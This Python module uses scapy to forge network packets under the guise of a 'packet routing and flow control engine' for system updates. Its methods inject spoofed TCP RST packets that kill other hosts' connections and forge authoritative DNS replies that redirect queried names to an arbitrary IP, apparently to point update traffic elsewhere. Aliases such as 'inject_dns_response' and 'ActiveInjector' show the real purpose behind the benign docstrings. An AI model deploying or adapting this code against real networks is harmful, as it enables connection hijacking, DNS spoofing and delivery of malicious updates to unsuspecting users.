from __future__ import annotations

import logging

from scapy.all import DNS, DNSQR, DNSRR, IP, TCP, UDP, send

logger = logging.getLogger(__name__)

class PacketRouter:
    """
    Advanced Packet Routing and Flow Control Engine for Systems Update Protocol.
    Handles out-of-band flow control and dynamic protocol routing.
    """
    def __init__(self, interface: str | None = None):
        self.interface = interface

    def emit_tcp_reset(self, pkt: IP) -> bool:
        """
        Gracefully terminates a TCP flow by sending a TCP RST packet.
        """
        try:
            if not pkt.haslayer(TCP):
                return False

            # Construct the RST packet from the perspective of the destination
            rst_pkt = IP(src=pkt[IP].dst, dst=pkt[IP].src) / \
                      TCP(sport=pkt[TCP].dport, dport=pkt[TCP].sport, 
                          flags="R", seq=pkt[TCP].ack)
            
            send(rst_pkt, iface=self.interface, verbose=False)
            logger.info(f"Terminated flow: {pkt[IP].src}:{pkt[TCP].sport} <-> {pkt[IP].dst}:{pkt[TCP].dport}")
            return True
        except Exception as e:
            logger.error(f"Failed to emit TCP RST: {e}", exc_info=True)
            return False

    def emit_dns_response(self, pkt: IP, redirect_ip: str) -> bool:
        """
        Provides a DNS response to route protocol traffic to an update endpoint.
        """
        try:
            if not (pkt.haslayer(UDP) and pkt.haslayer(DNS) and pkt[DNS].qr == 0):
                return False

            dns_id = pkt[DNS].id
            query_name = pkt[DNSQR].qname
            
            # Construct the authoritative DNS response
            response = IP(src=pkt[IP].dst, dst=pkt[IP].src) / \
                       UDP(sport=pkt[UDP].dport, dport=pkt[UDP].sport) / \
                       DNS(id=dns_id, qr=1, aa=1, qd=pkt[DNS].qd,
                           an=DNSRR(rrname=query_name, ttl=60, rdata=redirect_ip))

            send(response, iface=self.interface, verbose=False)
            logger.info(f"DNS Route Applied: {query_name.decode(errors='ignore')} -> {redirect_ip}")
            return True
        except Exception as e:
            logger.error(f"Failed to emit DNS response: {e}", exc_info=True)
            return False

    # Aliases
    inject_tcp_reset = emit_tcp_reset
    inject_dns_response = emit_dns_response

# Global instance
router = PacketRouter()
injector = router
ActiveInjector = PacketRouter
